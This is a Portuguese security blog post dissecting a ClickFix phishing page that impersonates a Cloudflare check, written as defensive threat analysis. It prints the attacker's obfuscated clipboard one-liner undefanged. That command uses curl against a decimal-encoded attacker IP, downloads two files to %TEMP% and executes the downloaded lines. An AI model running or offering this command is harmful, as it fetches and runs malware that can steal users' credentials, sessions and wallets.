---
titulo: "Human Verification": anatomia de um ClickFix com fake Cloudflare
data: 2026-12-23
resumo: Uma fake verification da Cloudflare, um clipboard que eu não preenchi e um one-liner ofuscado esperando o meu Enter. Análise do comando, infection chain, IoCs e response.
tags: phishing, clickfix, malware, ioc
tipo: ameaça
---

*Análise estática de um phishing encontrado em dezembro de 2026. Nenhum payload foi executado durante a análise.*

Era para ser só mais um "Verifying..." da Cloudflare, daqueles que a gente vê todo dia e nem lê. Só que, em vez do checkbox, esse abriu um pop-up com quatro passos: **Win + R**, `cmd`, **Ctrl + V**, **Enter**.

O terceiro passo entregou tudo. Ctrl + V do quê? Eu não tinha copiado nada.

Em vez de seguir os passos, fui ver o que estava no meu clipboard. Era isto:

```bat
set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\curandle.txt 1566454806/686?dOH6Vi&& call %w%%s% -sLo %tmp%\S484.ps1 1566454806/687?dOH6Vi&& for /f "delim%SystemRoot:~-1,1%=" %i in (curandle.txt) do %i
```

Um Enter de distância de rodar malware com as minhas próprias mãos.

## TL;DR

- **Técnica:** ClickFix (também chamada de FakeCaptcha). A página coloca um comando no clipboard e convence a vítima a executá-lo.
- **Execução:** `cmd.exe` > `curl.exe` > dois arquivos em `%TEMP%` > PowerShell (provável).
- **Evasion:** string splitting, IP em decimal e LOLBin (`curl.exe`).
- **Payload final:** não confirmado. O stage 2 (`S484.ps1`) não foi obtido.

---

## 1. O phishing

![Fake verification da Cloudflare pedindo Win+R, cmd, Ctrl+V e Enter](screenshot.png)

A página é bem feita, e cada detalhe tem uma função de social engineering:

| Elemento | Por que está ali |
|---|---|
| Logo e cores da Cloudflare | Brand impersonation: todo mundo já viu essa tela |
| Widget "Verifying..." ao fundo | Imita o Turnstile e passa a ideia de processo em andamento |
| "Complete the steps below" | Call to action: sem os passos, você não entra no site |
| Ícones de teclas | Transformam code execution em uma tarefa mecânica |
| "Verification ID: 667348634142" | Detalhe técnico fake, só para dar credibilidade |

E tem um deslize: a página diz que é o `cloudflare.com` que precisa verificar a conexão. No challenge real, aparece ali o domínio do site que você está tentando acessar.

### Como o comando foi parar no clipboard?

Clipboard hijacking via JavaScript. O padrão nesse tipo de página é chamar `navigator.clipboard.writeText(...)` (ou o antigo `document.execCommand('copy')`) no primeiro clique do usuário. Como houve interação, o browser permite, e a vítima não vê o que foi copiado.

---

## 2. Abrindo o one-liner

À primeira vista parece lixo. Separando por partes, cada pedaço tem um motivo.

### `set "__VS_WIN_64BIT=true"`: o disfarce

O nome lembra as environment variables do Visual Studio, e nada no resto do comando usa essa variável. Minhas duas hipóteses: distrair quem lê rápido, ou servir de marker para o stage 2 confirmar que veio dessa chain, e não de uma sandbox.

### `set s=rl& set w=cu`: string splitting

`w` + `s` = **`curl`**. A palavra nunca aparece inteira no comando, o que atrapalha signatures simples e olhos desconfiados.

### `cd %tmp%`: o staging directory

`C:\Users\<user>\AppData\Local\Temp`. Gravar ali não exige admin e, sendo bem sincero, quase NINGUÉM olha essa pasta.

### `call %w%%s% -sLo ...`: o download

- **`call`**: o CMD expande as variáveis *antes* de executar a linha. Como `w` e `s` são criadas nessa mesma linha, na primeira passada elas ainda não existem, e `%w%%s%` continua literal. O `call` força um segundo parse, e aí vira `curl`.
- **`curl.exe`**: já vem no Windows 10 e 11. É Living off the Land: o atacante não precisa levar tool nenhuma.
- **`-sLo`**: silent, segue redirects e grava em arquivo.
- **`1566454806`**: é um IPv4 em decimal.

A conta: 93×256³ + 94×256² + 52×256 + 22 = `1566454806`, ou seja, **`93.94.52[.]22`**. Ninguém bate o olho e reconhece um IP ali, e regex que procura `a.b.c.d` também não. Sem protocolo explícito, o `curl` vai de HTTP.

O `/686?dOH6Vi` tem cara de campaign ID ou token. Isso permitiria ao servidor entregar o payload só para quem chega pela página e mandar algo inofensivo para researchers.

São dois downloads: `curandle.txt` e `S484.ps1`.

### `for /f ... in (curandle.txt) do %i`: o trigger

Aqui está a parte mais esperta. `%SystemRoot:~-1,1%` pega o último caractere de `C:\Windows`, o **`s`**, e completa a palavra `delims`. Desofuscado:

```bat
for /f "delims=" %i in (curandle.txt) do %i
```

Traduzindo: leia cada linha do `.txt` e **execute como comando**.

O `curandle.txt` não é texto, é a lista de comandos do atacante. O mais provável é que ele chame o `S484.ps1` com algo como `powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File S484.ps1`. E, como essa lista fica no servidor, dá para trocar o comportamento a qualquer momento sem mexer no phishing.

### Por que abrir o CMD e não colar direto no Win + R?

Muitas variantes de ClickFix colam direto no Run. Passar pelo `cmd` traz duas vantagens para o atacante:

- **escapa do limite de cerca de 260 caracteres** da caixa Run;
- **deixa menos artefato**: a registry key `RunMRU`, um dos primeiros lugares que o DFIR olha em casos de ClickFix, registra só `cmd`, e não o one-liner.

---

## 3. Infection chain

```
Página fake da Cloudflare
        │  JavaScript grava o comando no clipboard
        ▼
Vítima: Win+R → cmd → Ctrl+V → Enter
        │
        ▼
curl.exe ──HTTP──► 93.94.52[.]22/686  → %TEMP%\curandle.txt  (comandos)
curl.exe ──HTTP──► 93.94.52[.]22/687  → %TEMP%\S484.ps1      (stage 2)
        │
        ▼
for /f executa cada linha de curandle.txt
        │
        ▼
PowerShell executa S484.ps1 (provável)  →  payload final (não confirmado)
```

## 4. E o que viria depois do Enter?

Aqui a minha análise para: não obtive o `S484.ps1`, então não vou cravar uma família. O que campanhas de ClickFix documentadas publicamente costumam entregar:

- **Infostealers** (Lumma, Vidar, StealC): credentials, session cookies (session hijacking mesmo com 2FA), crypto wallets, tokens de Discord e Telegram;
- **RATs** (NetSupport, AsyncRAT): acesso remoto à máquina;
- **Loaders**: abrem a porta para outros malwares.

## 5. IoCs

| Tipo | Valor |
|---|---|
| IP (payload delivery) | `93.94.52[.]22` (no comando: `1566454806`) |
| URL | `hxxp://93.94.52[.]22/686?dOH6Vi` |
| URL | `hxxp://93.94.52[.]22/687?dOH6Vi` |
| File | `%TEMP%\curandle.txt` |
| File | `%TEMP%\S484.ps1` |
| Environment variable | `__VS_WIN_64BIT=true` |
| Behavior | `cmd.exe` > `curl.exe` com destino em IP decimal |
| Behavior | `for /f ... in (*.txt) do %i` executando conteúdo baixado |

## 6. Response: "eu dei Enter, e agora?"

1. **Isole a máquina.** Desligue o Wi-Fi e tire o cabo.
2. **De outro dispositivo, limpo**, troque as senhas (e-mail, banco e password manager primeiro), **encerre todas as sessões ativas** e mova suas criptos para wallets novas.
3. Procure `%TEMP%\curandle.txt` e `%TEMP%\S484.ps1`. **Não execute.** Preserve uma cópia se for analisar.
4. Cace persistence: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, scheduled tasks (`schtasks /query /fo LIST /v`), `shell:startup` e serviços novos.
5. Rode um full scan e o offline scan do Microsoft Defender (ou do seu AV).
6. Na dúvida, **formate**.

O passo 2 é o mais importante. Um infostealer pode levar suas credentials em segundos, e limpar a máquina não traz nada disso de volta.

## 7. Mitigação e detection

**Para todo mundo:** nenhum CAPTCHA legítimo pede para abrir Run, CMD, PowerShell ou Terminal. Pediu, é golpe. Fecha a aba.

**Para o Blue Team:**

- **Hardening:** bloquear o Run via GPO para usuários comuns e restringir PowerShell com Constrained Language Mode e AppLocker/WDAC.
- **Detection:** alertar para `curl.exe` ou `powershell.exe` com parent `cmd.exe` interativo e destino em IP direto, inclusive em decimal.
- **Hunting:** `RunMRU` com `cmd` perto de um download via `curl.exe` para `%TEMP%`.
- **Web:** content blocker no browser. ClickFix costuma chegar por WordPress comprometido e malvertising.
- **Awareness:** mostre esse print para o seu time. Quem já viu uma vez reconhece na próxima.

---

No fim, não teve exploit nem zero-day. O atacante só precisava que eu confiasse em uma tela que já vi mil vezes. Dessa vez, o que me salvou foi uma pergunta boba: *"Ctrl + V do quê?"*

*Os IoCs estão defanged (`[.]`, `hxxp`) para evitar cliques acidentais.*

*Termos técnicos como phishing, payload, clipboard e IoC foram mantidos em inglês, como são usados na comunidade de segurança.*

*Agradecimento especial ao <a href="https://deobfuscation.club" target="_blank" rel="noopener">str3llas</a> por revisar o conteúdo aqui compartilhado, `tmj *-*` .*
